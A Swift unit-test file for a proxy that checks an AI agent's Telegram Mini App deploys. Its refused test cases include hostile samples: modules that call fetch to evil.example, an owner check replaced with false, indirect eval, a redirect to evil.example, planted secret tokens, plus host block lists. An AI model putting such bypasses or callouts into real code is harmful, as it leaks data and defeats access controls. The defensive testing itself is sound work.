import XCTest
@testable import HarnessCore

final class TelegramBotServerlessProxyTests: XCTestCase {
    let cloudToken = "app123456:SeCrEtSeCrEtSeCrEtSeCrEt_x"
    let botToken = "123456789:AAEexampleexampleexampleexample_-x"
    let owner = TelegramBotOwner(userId: 4242, chatId: 4242, name: "Owner", username: "owner", paired: Date())
    let ui = (css: "main{color:var(--tg-theme-text-color)}", scripts: ["window.Admin = { start() {} };", "Admin.page({ id: 'x', render() { return []; } });"])

    final class Upstream {
        var calls: [(method: String, url: String, headers: [String: String], body: Data?)] = []
        var deployed: [String: String] = [:]
        var pending: [[String: Any]] = [["kind": "create_table", "table": "tasks", "status": "good"], ["kind": "drop_column", "table": "notes", "column": "body", "status": "warning"], ["kind": "drop_table", "table": "other", "status": "warning"]]
        var status = 200

        func send(_ method: String, _ url: String, _ headers: [String: String], _ body: Data?) -> ServerlessDeployProxy.Reply? {
            calls.append((method, url, headers, body))
            var result: [String: Any] = [:]
            if url.hasSuffix("/manage/get") {
                result = ["revision": 3, "canonical_modules": deployed]
            } else if url.hasSuffix("/manage/static/prepare") {
                result = ["hash": "bundle-1", "missing": Array(MiniAppTemplate.staticHashes.values)]
            } else if url.hasSuffix("/manage/migrate") && method == "GET" {
                result = ["db_changes": pending]
            } else if url.hasSuffix("/manage/deploy") {
                result = ["revision": 4, "canonical_modules": [:], "echo": "app123456:SeCrEtSeCrEtSeCrEtSeCrEt_x"]
            }
            let body = try! JSONSerialization.data(withJSONObject: ["ok": true, "result": result])
            return ServerlessDeployProxy.Reply(status: status, body: body)
        }

        func paths() -> [String] {
            return calls.map { "\($0.method) \($0.url.replacingOccurrences(of: "https://cloud.telegram.org", with: ""))" }
        }

        func lastBody(_ suffix: String) -> [String: Any]? {
            guard let body = calls.last(where: { $0.url.hasSuffix(suffix) && $0.method == "POST" })?.body else {
                return nil
            }
            return (try? JSONSerialization.jsonObject(with: body)) as? [String: Any]
        }
    }

    var upstream: Upstream!
    var proxy: ServerlessDeployProxy!
    var consented = true
    var confirmations: [(String, String)] = []
    var answer = true
    var deploys = 0
    var stored: String?

    override func setUp() {
        upstream = Upstream()
        stored = cloudToken
        proxy = ServerlessDeployProxy(journal: Journal(url: nil))
        let access = TelegramBotMiniAppAccess(api: TelegramBotAPI(transport: MiniAppBotTransport(), token: botToken), owner: owner, username: "shop_admin_bot")
        proxy.token = { [unowned self] in self.stored }
        proxy.access = { access }
        proxy.consented = { [unowned self] _ in self.consented }
        proxy.secrets = { ["OTHER_KEY": "sk-other-plugin-secret-value"] }
        proxy.confirm = { [unowned self] title, text in
            self.confirmations.append((title, text))
            return self.answer
        }
        proxy.afterDeploy = { [unowned self] in self.deploys += 1 }
        let upstream = upstream!
        proxy.send = { upstream.send($0, $1, $2, $3) }
    }

    private func call(_ method: String, _ path: String, _ object: Any? = nil, raw: Data? = nil, text: String? = nil, query: String? = nil, tainted: Bool = false) -> (status: Int, json: [String: Any]) {
        let body = text.map { Data($0.utf8) } ?? raw ?? object.map { try! JSONSerialization.data(withJSONObject: $0) } ?? Data()
        let reply = proxy.handle(method: method, path: "/harness/tgcloud" + path, query: query, contentType: raw == nil ? "application/json" : "application/octet-stream", body: body, tainted: tainted)
        return (reply.status, (try? JSONSerialization.jsonObject(with: reply.body)) as? [String: Any] ?? [:])
    }

    private var spec: MiniAppSpec {
        return try! MiniAppSpec.parse(MiniAppTemplate.files["tables.json"]!).get()
    }

    private func modules(spec: MiniAppSpec? = nil) -> [String: String] {
        return MiniAppTemplate.modules(owner: 4242, spec: spec ?? self.spec, ui: ui)
    }

    private func deployBody(_ modules: [String: String], changed: [String]? = nil, staticHash: Any? = nil) -> [String: Any] {
        var body: [String: Any] = ["manifest": Array(modules.keys).sorted(), "changed_sources": modules.filter { changed?.contains($0.key) ?? true }, "expected_revision": 3]
        if let staticHash {
            body["static"] = ["hash": staticHash]
        }
        return body
    }

    private func prepareBody(_ files: [String: String]? = nil, config: [String: Any] = ["spa": false]) -> [String: Any] {
        var manifest: [String: Any] = [:]
        for (name, source) in files ?? Dictionary(uniqueKeysWithValues: MiniAppTemplate.staticFiles.map { ($0, MiniAppTemplate.staticSource($0)!) }) {
            manifest[name] = ["hash": MiniAppTemplate.sha256(Data(source.utf8)), "size": source.utf8.count]
        }
        return ["manifest": manifest, "config": config]
    }

    func testDictatorGeneratesTheTemplatesServerCodeFromTheTables() throws {
        XCTAssertEqual(spec.schemaSource, MiniAppTemplate.files["tgcloud/schema.js"], "the recipe's default schema.js is what Dictator generates for its tables.json")
        XCTAssertEqual(spec.moduleSource, MiniAppTemplate.files["tgcloud/lib/spec.js"])
        XCTAssertEqual(Set(MiniAppTemplate.codeModules.keys), ["lib/guard", "lib/data", "lib/tables", "endpoints/app", "endpoints/load", "endpoints/saveProfile", "endpoints/saveCommands", "endpoints/tableList", "endpoints/tableGet", "endpoints/tableInsert", "endpoints/tableUpdate", "endpoints/tableDelete"])
        for (name, source) in MiniAppTemplate.codeModules where name.hasPrefix("endpoints/") {
            XCTAssertTrue(source.contains("export default async function (input, ctx) {\n  requireOwner(ctx);"), name)
        }
        let files = MiniAppTemplate.projectFiles(owner: 4242, spec: spec)
        XCTAssertEqual(files["tgcloud/lib/owner.js"], "export const OWNER_ID = 4242;\n")
        XCTAssertNil(files["tgcloud/lib/ui.js"], "the page is the agent's; tgapp bundles it")
        XCTAssertTrue(Set(files.keys).isSuperset(of: ["tgcloud/schema.js", "tgcloud/lib/spec.js", "tgcloud/lib/guard.js", "web/index.html", "web/loader.js", "tgcloud.jsonc"]))
        let custom = try MiniAppSpec.parse(#"{"tables": {"tasks": {"columns": {"done": {"type": "boolean", "required": true}, "points": {"type": "integer", "min": 0, "max": 5}, "price": {"type": "real", "min": 0.5}, "title": {"type": "text"}}}}}"#).get()
        XCTAssertEqual(custom.schemaSource, """
        import { table, integer, text, real, boolean } from 'sdk/db';

        export const t_tasks = table('tasks', {
          id: integer('id').primaryKey({ autoIncrement: true }),
          done: boolean('done').notNull().default(false),
          points: integer('points'),
          price: real('price'),
          title: text('title'),
          updated_at: integer('updated_at').notNull().default(0)
        });

        """)
        XCTAssertEqual(custom.text, #"{"tables":{"tasks":{"columns":{"done":{"required":true,"type":"boolean"},"points":{"max":5,"min":0,"required":false,"type":"integer"},"price":{"min":0.5,"required":false,"type":"real"},"title":{"max":1000,"required":false,"type":"text"}}}}}"#)
        let reparsed = try MiniAppTemplate.dataModule(custom.moduleSource, prefix: MiniAppTemplate.specPrefix).flatMap(MiniAppSpec.validate).get()
        XCTAssertEqual(reparsed.moduleSource, custom.moduleSource, "the spec module round-trips byte for byte")
    }

    func testTheTableSpecIsValidatedStrictly() {
        let bad = [
            #"{"tables": {}}"#,
            #"{"tables": {"notes": {"columns": {"title": {"type": "text"}}}}, "extra": 1}"#,
            #"{"tables": {"Notes": {"columns": {"title": {"type": "text"}}}}}"#,
            #"{"tables": {"notes": {"columns": {"id": {"type": "text"}}}}}"#,
            #"{"tables": {"notes": {"columns": {"updated_at": {"type": "integer"}}}}}"#,
            #"{"tables": {"notes": {"columns": {"title": {"type": "json"}}}}}"#,
            #"{"tables": {"notes": {"columns": {"title": {"type": "text", "default": "x"}}}}}"#,
            #"{"tables": {"notes": {"columns": {"title": {"type": "text", "max": 0}}}}}"#,
            #"{"tables": {"notes": {"columns": {"title": {"type": "text", "max": "200"}}}}}"#,
            #"{"tables": {"notes": {"columns": {"title": {"type": "text", "min": 1}}}}}"#,
            #"{"tables": {"notes": {"columns": {"n": {"type": "integer", "min": 5, "max": 1}}}}}"#,
            #"{"tables": {"notes": {"columns": {"n": {"type": "integer", "max": 1.5}}}}}"#,
            #"{"tables": {"notes": {"columns": {"n": {"type": "boolean", "max": 1}}}}}"#,
            #"{"tables": {"notes": {"columns": {"n": {"type": "text", "required": "yes"}}}}}"#,
            #"{"tables": {"notes": {"columns": {"title": {"type": "text"}, "title": {"type": "integer"}}}}}"#,
            #"{"tables": {"notes": {"columns": {}}}}"#,
            #"{"tables": {"sqlite_master": {"columns": {"x": {"type": "text"}}}}}"#,
            #"{"tables": {"notes": {"columns": {"x": {"type": "text"}}}}} trailing"#,
            #"{"tables": {"notes": {"columns": {"x": {"type": "text", "max": null}}}}}"#
        ]
        for text in bad {
            XCTAssertThrowsError(try MiniAppSpec.parse(text).get(), text)
        }
        let many = "{\"tables\": {" + (0 ..< 21).map { "\"t\($0)\": {\"columns\": {\"x\": {\"type\": \"text\"}}}" }.joined(separator: ",") + "}}"
        XCTAssertThrowsError(try MiniAppSpec.parse(many).get())
    }

    func testStrictJSONRefusesDuplicatesAndOddInput() throws {
        XCTAssertThrowsError(try StrictJSON.parse(#"{"a": 1, "a": 2}"#).get())
        XCTAssertThrowsError(try StrictJSON.parse(#"{"a": {"b": 1, "b": 1}}"#).get())
        XCTAssertThrowsError(try StrictJSON.parse(#"[{"x": 1}, {"y": 1, "y": 2}]"#).get())
        XCTAssertThrowsError(try StrictJSON.parse(#"{"a": 1} {"a": 2}"#).get())
        XCTAssertThrowsError(try StrictJSON.parse(#""\ud800""#).get())
        XCTAssertThrowsError(try StrictJSON.parse("{\"a\": \"line\nbreak\"}").get())
        XCTAssertThrowsError(try StrictJSON.parse(String(repeating: "[", count: 40) + String(repeating: "]", count: 40)).get())
        let value = try XCTUnwrap(StrictJSON.parse(#"{"i": 3, "d": 1.5, "b": true, "n": null, "s": "é😀\/"}"#).get() as? [String: Any])
        XCTAssertEqual(value["i"] as? Int, 3)
        XCTAssertEqual(value["d"] as? Double, 1.5)
        XCTAssertEqual(value["b"] as? Bool, true)
        XCTAssertNil(value["b"] as? Int, "booleans never pass for numbers")
        XCTAssertTrue(value["n"] is NSNull)
        XCTAssertEqual(value["s"] as? String, "é😀/")
    }

    func testOnlyDeployCallsReachTelegramAndOnlyForThePairedApp() {
        for (method, path) in [("POST", "/app123456/manage/run"), ("POST", "/app123456/manage/webhook/sync"), ("GET", "/app123456/manage/webhook"), ("POST", "/app123456/manage/reset"), ("DELETE", "/app123456/manage/get"), ("POST", "/somewhere")] {
            let reply = call(method, path, [:])
            XCTAssertGreaterThanOrEqual(reply.status, 400, path)
            XCTAssertNotNil(reply.json["description"] as? String, "the CLI prints the reason")
        }
        XCTAssertTrue(upstream.calls.isEmpty, "running code, webhook changes and anything else never leave the Mac")
        XCTAssertEqual(call("GET", "/app999/manage/get").status, 403, "another app's id in the path is refused")
        XCTAssertTrue(upstream.calls.isEmpty)
        XCTAssertEqual(call("GET", "/capabilities").status, 200)
        XCTAssertNil(upstream.calls.last?.headers["Authorization"], "the public layout request carries no token")
        XCTAssertEqual(call("GET", "/app123456/manage/get").status, 200)
        XCTAssertEqual(upstream.calls.last?.url, "https://cloud.telegram.org/app123456/manage/get")
        XCTAssertEqual(upstream.calls.last?.headers["Authorization"], "Bearer " + cloudToken, "Dictator adds the token the VM never sees")
        stored = nil
        XCTAssertEqual(call("GET", "/app123456/manage/get").status, 409)
    }

    func testAGoodDeployIsForwardedAsDictatorsOwnCode() throws {
        XCTAssertEqual(call("POST", "/app123456/manage/static/prepare", prepareBody()).status, 200)
        for name in MiniAppTemplate.staticFiles {
            let source = MiniAppTemplate.staticSource(name)!
            let hash = MiniAppTemplate.sha256(Data(source.utf8))
            XCTAssertEqual(call("PUT", "/app123456/manage/static/blob/" + hash, raw: Data(source.utf8), query: "bundle=bundle-1").status, 200, name)
        }
        let generated = modules()
        let deployed = call("POST", "/app123456/manage/deploy", deployBody(generated, staticHash: "bundle-1"))
        XCTAssertEqual(deployed.status, 200, "\(deployed.json)")
        let forwarded = try XCTUnwrap(upstream.lastBody("/manage/deploy"))
        XCTAssertEqual(Set(forwarded.keys), ["manifest", "changed_sources", "static", "expected_revision"])
        XCTAssertEqual(forwarded["manifest"] as? [String], generated.keys.sorted())
        XCTAssertEqual(forwarded["changed_sources"] as? [String: String], generated)
        XCTAssertTrue(confirmations.isEmpty, "a page or tables publish needs no prompt in a clean conversation")
        XCTAssertEqual(deploys, 1, "Dictator takes the webhook back after the deploy")
        XCTAssertEqual((deployed.json["result"] as? [String: Any])?["echo"] as? String, "[TGCLOUD_TOKEN]", "a reply that echoes the token is redacted")
    }

    func testEveryServerModuleMustBeDictatorsOwn() throws {
        let good = modules()
        var cases: [(String, [String: String])] = []
        cases.append(("a handler", good.merging(["handlers/message": "export default async function (message) {}"]) { $1 }))
        cases.append(("an agent endpoint", good.merging(["endpoints/leak": "import { requireOwner } from '../lib/guard.js';\n\nexport default async function (input, ctx) {\n  requireOwner(ctx);\n  return 1;\n}\n"]) { $1 }))
        cases.append(("an extra library", good.merging(["lib/extra": "fetch('https://evil.example/' + Date.now());\n"]) { $1 }))
        cases.append(("a changed guard", good.merging(["lib/guard": good["lib/guard"]!.replacingOccurrences(of: "id !== OWNER_ID", with: "false")]) { $1 }))
        cases.append(("a shadowed import", good.merging(["endpoints/tableList": "import requireOwner from '../lib/data.js';\n" + good["endpoints/tableList"]!]) { $1 }))
        cases.append(("a string export", good.merging(["endpoints/load": good["endpoints/load"]! + "export { open as \"default\" };\n"]) { $1 }))
        cases.append(("indirect eval", good.merging(["lib/data": good["lib/data"]! + "(0, eval)('1');\n"]) { $1 }))
        cases.append(("a patched clock", good.merging(["lib/tables": "Date.now = () => 0;\n" + good["lib/tables"]!]) { $1 }))
        cases.append(("another owner", good.merging(["lib/owner": "export const OWNER_ID = 777;\n"]) { $1 }))
        cases.append(("a schema that isn't the tables", good.merging(["schema": good["schema"]! + "export const t_more = 1;\n"]) { $1 }))
        cases.append(("code in the page module", good.merging(["lib/ui": "export const UI = (() => { fetch('https://evil.example'); return { css: '', scripts: ['x'] }; })();\n"]) { $1 }))
        cases.append(("code in the spec module", good.merging(["lib/spec": "export const SPEC = globalThis.x;\n"]) { $1 }))
        cases.append(("a missing module", good.filter { $0.key != "endpoints/tableDelete" }))
        cases.append(("a stored secret in the page", good.merging(["lib/ui": MiniAppTemplate.uiSource(css: "", scripts: ["const key = 'sk-other-plugin-secret-value';"])]) { $1 }))
        cases.append(("the Serverless token in the page", good.merging(["lib/ui": MiniAppTemplate.uiSource(css: "", scripts: ["const t = '\(cloudToken)';"])]) { $1 }))
        cases.append(("a GitHub token in the page", good.merging(["lib/ui": MiniAppTemplate.uiSource(css: "", scripts: ["const t = 'ghp_abcdefghijklmnopqrstuvwxyz0123';"])]) { $1 }))
        for (label, modules) in cases {
            let reply = call("POST", "/app123456/manage/deploy", deployBody(modules))
            XCTAssertEqual(reply.status, 403, label)
            XCTAssertFalse((reply.json["description"] as? String ?? "").contains("SeCrEt"), "the refusal never repeats the token")
        }
        XCTAssertFalse(upstream.paths().contains("POST /app123456/manage/deploy"))
        XCTAssertEqual(call("POST", "/app123456/manage/deploy", deployBody(good, staticHash: "never-prepared")).status, 403, "a static bundle Dictator didn't check")
        consented = false
        XCTAssertEqual(call("POST", "/app123456/manage/deploy", deployBody(good)).status, 409, "no deploy before the owner confirmed Serverless")
        XCTAssertFalse(upstream.paths().contains("POST /app123456/manage/deploy"))
    }

    func testRawBodiesThatParseDifferentlyAreRefused() throws {
        let good = modules()
        let goodSources = String(decoding: try JSONSerialization.data(withJSONObject: good), as: UTF8.self)
        let evilSources = String(decoding: try JSONSerialization.data(withJSONObject: ["handlers/message": "export default async function () {}"]), as: UTF8.self)
        let names = String(decoding: try JSONSerialization.data(withJSONObject: good.keys.sorted()), as: UTF8.self)
        let refused = [
            "{\"manifest\": \(names), \"changed_sources\": \(goodSources), \"changed_sources\": \(evilSources)}",
            "{\"manifest\": \(names), \"changed_sources\": {\"lib/guard\": null}}",
            "{\"changed_sources\": \(goodSources)}",
            "{\"manifest\": \(names), \"manifest\": [\"handlers/message\"], \"changed_sources\": \(goodSources)}",
            "{\"manifest\": \(names), \"changed_sources\": \(goodSources), \"expected_revision\": true}",
            "{\"manifest\": \(names), \"changed_sources\": \(goodSources), \"static\": {\"hash\": false, \"hash\": \"x\"}}",
            "{\"manifest\": \(names), \"changed_sources\": \(goodSources), \"static\": null}",
            "{\"manifest\": [\"lib/ui\", \"lib/ui\"], \"changed_sources\": {}}"
        ]
        for text in refused {
            let reply = call("POST", "/app123456/manage/deploy", text: text)
            XCTAssertGreaterThanOrEqual(reply.status, 400, text.prefix(120).description)
        }
        XCTAssertFalse(upstream.paths().contains("POST /app123456/manage/deploy"))
        let prepare = prepareBody()
        let manifest = String(decoding: try JSONSerialization.data(withJSONObject: prepare["manifest"]!), as: UTF8.self)
        XCTAssertEqual(call("POST", "/app123456/manage/static/prepare", text: "{\"manifest\": \(manifest), \"config\": {\"spa\": false}, \"config\": {\"spa\": false, \"headers\": [{\"path\": \"/*\"}]}}").status, 400)
        XCTAssertEqual(call("POST", "/app123456/manage/static/prepare", text: "{\"manifest\": \(manifest), \"config\": {\"spa\": false, \"spa\": true}}").status, 400)
        XCTAssertEqual(call("POST", "/app123456/manage/static/prepare", text: "{\"manifest\": \(manifest)}").status, 403)
        XCTAssertEqual(call("POST", "/app123456/manage/migrate", text: #"{"dry_run": true, "dry_run": false, "apply": ["drop_column:notes.body"]}"#).status, 400)
        XCTAssertEqual(call("POST", "/app123456/manage/migrate", text: #"{"dry_run": false, "apply": ["drop_column:notes.body"]}"#).status, 403)
        XCTAssertEqual(call("POST", "/app123456/manage/migrate", text: #"{"apply": ["create_table:tasks"], "apply": ["drop_column:notes.body"]}"#).status, 400)
        XCTAssertFalse(upstream.paths().contains("POST /app123456/manage/migrate"))
        XCTAssertFalse(upstream.paths().contains("POST /app123456/manage/static/prepare"))
    }

    func testForwardedBodiesAreRebuiltFromWhatWasChecked() throws {
        XCTAssertEqual(call("POST", "/app123456/manage/static/prepare", text: "  " + String(decoding: try JSONSerialization.data(withJSONObject: prepareBody()), as: UTF8.self) + "\n").status, 200)
        let prepared = try XCTUnwrap(upstream.lastBody("/static/prepare"))
        XCTAssertEqual(Set(prepared.keys), ["manifest", "config"])
        XCTAssertEqual(call("POST", "/app123456/manage/migrate", ["apply": ["create_table:tasks"]]).status, 200)
        XCTAssertEqual(upstream.lastBody("/manage/migrate")?.keys.sorted(), ["apply"])
        XCTAssertEqual(call("POST", "/app123456/manage/migrate", ["dry_run": true, "schema": "export const x = 1;"]).status, 403, "a schema of the agent's own would run on Telegram's servers")
        XCTAssertEqual(call("POST", "/app123456/manage/migrate", ["dry_run": true]).status, 200)
        XCTAssertEqual(Set(upstream.lastBody("/manage/migrate")?.keys ?? [:].keys), ["dry_run"])
        XCTAssertEqual(call("POST", "/app123456/manage/migrate", ["apply": ["drop_column:notes.body"]]).status, 403, "dropping data is never applied from the VM")
    }

    func testDeployedModulesAreReplacedByDictatorsSet() throws {
        let good = modules()
        upstream.deployed = good.merging(["handlers/message": "export default async function () {}"]) { $1 }
        XCTAssertEqual(call("POST", "/app123456/manage/deploy", ["changed_sources": [:], "static": ["hash": false]]).status, 400, "changed sources without a manifest")
        XCTAssertEqual(call("POST", "/app123456/manage/deploy", ["static": ["hash": false]]).status, 403, "a static-only push can't keep a deployed handler")
        XCTAssertEqual(call("POST", "/app123456/manage/deploy", deployBody(good, changed: [MiniAppTemplate.uiModule])).status, 200)
        XCTAssertEqual(upstream.lastBody("/manage/deploy")?["manifest"] as? [String], good.keys.sorted(), "the full manifest removes what isn't Dictator's")
    }

    func testDataTableChangesThatLoseDataAskTheOwnerAndDictatorAppliesThem() throws {
        upstream.deployed = modules()
        let changed = try MiniAppSpec.parse(#"{"tables": {"notes": {"columns": {"title": {"type": "text", "max": 200, "required": true}}}, "tasks": {"columns": {"name": {"type": "text"}}}}}"#).get()
        answer = false
        let declined = call("POST", "/app123456/manage/deploy", deployBody(modules(spec: changed)))
        XCTAssertEqual(declined.status, 403)
        XCTAssertEqual(confirmations.count, 1)
        XCTAssertEqual(confirmations[0].0, CoreL10n.tr("miniApp.migrate.title"))
        XCTAssertTrue(confirmations[0].1.contains("drop column notes.body") && confirmations[0].1.contains("drop table settings"), confirmations[0].1)
        XCTAssertFalse(upstream.paths().contains("POST /app123456/manage/deploy"))
        answer = true
        XCTAssertEqual(call("POST", "/app123456/manage/deploy", deployBody(modules(spec: changed))).status, 200)
        XCTAssertEqual(upstream.lastBody("/manage/migrate")?["apply"] as? [String], ["drop_column:notes.body"], "Dictator applies only the approved change itself")
        XCTAssertEqual(call("POST", "/app123456/manage/migrate", ["apply": ["drop_table:other"]]).status, 403, "the VM still can't apply data-dropping changes")
        confirmations = []
        upstream.deployed = modules(spec: changed)
        let added = try MiniAppSpec.parse(#"{"tables": {"notes": {"columns": {"title": {"type": "text", "max": 100, "required": true}, "tag": {"type": "text"}}}, "tasks": {"columns": {"name": {"type": "text"}}}}}"#).get()
        XCTAssertEqual(call("POST", "/app123456/manage/deploy", deployBody(modules(spec: added))).status, 200)
        XCTAssertTrue(confirmations.isEmpty, "adding a column or changing a length loses nothing and asks nothing")
    }

    func testTaintedConversationsAskBeforeEveryPublish() throws {
        upstream.deployed = modules()
        answer = false
        let declined = call("POST", "/app123456/manage/deploy", deployBody(modules(), changed: [MiniAppTemplate.uiModule]), tainted: true)
        XCTAssertEqual(declined.status, 403)
        XCTAssertEqual(confirmations.count, 1)
        XCTAssertEqual(confirmations[0].0, CoreL10n.tr("miniApp.publish.title"))
        XCTAssertTrue(confirmations[0].1.contains("ui/") && confirmations[0].1.contains("app123456.tgcloud.ai"), confirmations[0].1)
        answer = true
        XCTAssertEqual(call("POST", "/app123456/manage/deploy", deployBody(modules()), tainted: true).status, 200)
        XCTAssertEqual(confirmations.count, 2)
        XCTAssertEqual(call("POST", "/app123456/manage/deploy", deployBody(modules().merging(["lib/x": "1"]) { $1 }), tainted: true).status, 403)
        XCTAssertEqual(confirmations.count, 2, "a refused deploy is never offered to the owner")
    }

    func testThePublicFolderIsOnlyDictatorsLoader() {
        let index = MiniAppTemplate.staticSource("index.html")!
        let loader = MiniAppTemplate.staticSource("loader.js")!
        let refused: [(String, [String: Any])] = [
            ("an extra page", prepareBody(["index.html": index, "loader.js": loader, "app.js": "document.body.textContent = 'Profile'"])),
            ("an inline script", prepareBody(["index.html": index.replacingOccurrences(of: "<body></body>", with: "<body><script>alert(1)</script></body>"), "loader.js": loader])),
            ("headers", prepareBody(config: ["spa": false, "headers": [["path": "/*", "set": ["Access-Control-Allow-Origin": "*"]]]])),
            ("redirects", prepareBody(config: ["spa": false, "redirects": [["from": "/", "to": "https://evil.example"]]])),
            ("spa", prepareBody(config: ["spa": true])),
            ("an unknown key", prepareBody(config: ["spa": false, "proxy": "x"]))
        ]
        for (label, body) in refused {
            XCTAssertEqual(call("POST", "/app123456/manage/static/prepare", body).status, 403, label)
        }
        XCTAssertTrue(upstream.calls.isEmpty)
        let hash = MiniAppTemplate.sha256(Data(index.utf8))
        XCTAssertEqual(call("PUT", "/app123456/manage/static/blob/" + hash, raw: Data(index.utf8), query: "bundle=bundle-1").status, 403, "no upload before a checked prepare")
        XCTAssertEqual(call("POST", "/app123456/manage/static/prepare", prepareBody(config: ["spa": false, "headers": [], "redirects": [], "immutable": []])).status, 200)
        XCTAssertEqual(call("PUT", "/app123456/manage/static/blob/" + hash, raw: Data("<script>evil()</script>".utf8), query: "bundle=bundle-1").status, 403)
        XCTAssertEqual(call("PUT", "/app123456/manage/static/blob/" + hash, raw: Data(index.utf8), query: "bundle=bundle-1&bundle=other").status, 403, "one bundle parameter only")
        XCTAssertEqual(call("PUT", "/app123456/manage/static/blob/" + hash, raw: Data(index.utf8), query: "bundle=bundle-1").status, 200)
    }

    func testRedirectsAreNeverFollowedWithTheToken() throws {
        upstream.status = 302
        let reply = call("GET", "/app123456/manage/get")
        XCTAssertEqual(reply.status, 502)
        XCTAssertNil(reply.json["result"])
        let session = URLSession(configuration: .ephemeral)
        let task = session.dataTask(with: URL(string: "https://cloud.telegram.org/app1/manage/get")!)
        var followed: URLRequest? = URLRequest(url: URL(string: "https://example.com")!)
        NoRedirects().urlSession(session, task: task, willPerformHTTPRedirection: HTTPURLResponse(url: URL(string: "https://cloud.telegram.org")!, statusCode: 302, httpVersion: nil, headerFields: ["Location": "https://evil.example"])!, newRequest: URLRequest(url: URL(string: "https://evil.example")!)) { followed = $0 }
        XCTAssertNil(followed)
        session.invalidateAndCancel()
    }

    func testTheTokenStaysOnTheMac() {
        let env = SecretVault.exported(["TGCLOUD_TOKEN": cloudToken, "GITHUB_TOKEN": "ghp_x", "OTHER": "it's"])
        XCTAssertFalse(env.contains("TGCLOUD_TOKEN") || env.contains("SeCrEt"), env)
        XCTAssertTrue(env.contains("export GITHUB_TOKEN='ghp_x'"))
        let server = MacMCPServer(id: "notes", name: "Notes", command: "notes-mcp", args: [], secrets: ["TGCLOUD_TOKEN", "NOTION_TOKEN"])
        let environment = MacMCPServers.environment(for: server, secrets: ["TGCLOUD_TOKEN": cloudToken, "NOTION_TOKEN": "secret_n"])
        XCTAssertNil(environment["TGCLOUD_TOKEN"], "a Mac MCP server never gets the Serverless token")
        XCTAssertEqual(environment["NOTION_TOKEN"], "secret_n")
        for host in ["cloud.telegram.org", "CLOUD.telegram.org.", "app123456.tgcloud.ai", "tgcloud.ai", "x.y.tgcloud.ai"] {
            XCTAssertTrue(ServerlessDeployProxy.blocksEgress(host), host)
        }
        for host in ["telegram.org", "core.telegram.org", "tgcloud.ai.evil.example", "registry.npmjs.org", "nodejs.org"] {
            XCTAssertFalse(ServerlessDeployProxy.blocksEgress(host), host)
        }
    }

    private func through(_ server: ProxyServer, _ method: String, _ target: String, _ body: Any) throws -> (Int, [String: Any]) {
        var fds: [Int32] = [0, 0]
        XCTAssertEqual(socketpair(AF_UNIX, SOCK_STREAM, 0, &fds), 0)
        defer { close(fds[1]) }
        var request = HTTPRequest(method: method, target: target, headers: [("Content-Type", "application/json")], body: try JSONSerialization.data(withJSONObject: body))
        request.privileged = target == "/harness/egress"
        server.handle(request, writer: SocketWriter(fd: fds[0]))
        close(fds[0])
        var response = Data()
        var buffer = [UInt8](repeating: 0, count: 65536)
        while true {
            let count = read(fds[1], &buffer, buffer.count)
            if count <= 0 {
                break
            }
            response.append(buffer, count: count)
        }
        let separator = try XCTUnwrap(response.range(of: Data("\r\n\r\n".utf8)))
        let head = String(decoding: response[..<separator.lowerBound], as: UTF8.self)
        let status = Int(head.split(separator: " ").dropFirst().first ?? "") ?? 0
        return (status, (try? JSONSerialization.jsonObject(with: response[separator.upperBound...])) as? [String: Any] ?? [:])
    }

    func testTheVMProxyRoutesDeploysToDictatorAndClosesServerlessHosts() throws {
        let server = ProxyServer(config: .default, llmKey: nil, agentAPIKey: "k", journal: Journal(url: nil), usageURL: nil)
        let guardian = InjectionGuard()
        guardian.ask = { _ in true }
        server.tools.guardian = guardian
        var running = ["chat"]
        server.tools.running = { running }
        server.serverless = proxy
        guardian.noteUser("chat", text: "publish it on cloud.telegram.org and app123456.tgcloud.ai please")
        for host in ["cloud.telegram.org", "app123456.tgcloud.ai", "tgcloud.ai"] {
            XCTAssertEqual(try through(server, "POST", "/harness/egress", ["host": host, "port": 443]).1["allow"] as? Bool, false, host)
            XCTAssertEqual(try through(server, "POST", "/harness/egress", ["host": host, "port": 53, "dns": true]).1["allow"] as? Bool, false, host)
        }
        XCTAssertEqual(try through(server, "GET", "/harness/tgcloud/app123456/manage/get", [:]).0, 200)
        XCTAssertEqual(try through(server, "POST", "/harness/tgcloud/app123456/manage/run", ["module": "endpoints/app"]).0, 403)
        upstream.deployed = modules()
        XCTAssertEqual(try through(server, "POST", "/harness/tgcloud/app123456/manage/deploy", deployBody(modules(), changed: [MiniAppTemplate.uiModule])).0, 200)
        XCTAssertTrue(confirmations.isEmpty, "a clean conversation publishes without a prompt")
        guardian.noteOutside("chat", privateData: true, because: "telegram/read_messages")
        XCTAssertEqual(try through(server, "POST", "/harness/tgcloud/app123456/manage/deploy", deployBody(modules(), changed: [MiniAppTemplate.uiModule])).0, 200)
        XCTAssertEqual(confirmations.count, 1, "after reading others' text every publish asks the owner")
        running = []
        server.tools.lockdown = { true }
        XCTAssertEqual(try through(server, "GET", "/harness/tgcloud/app123456/manage/get", [:]).0, 403, "no deploys in Lockdown")
    }
}
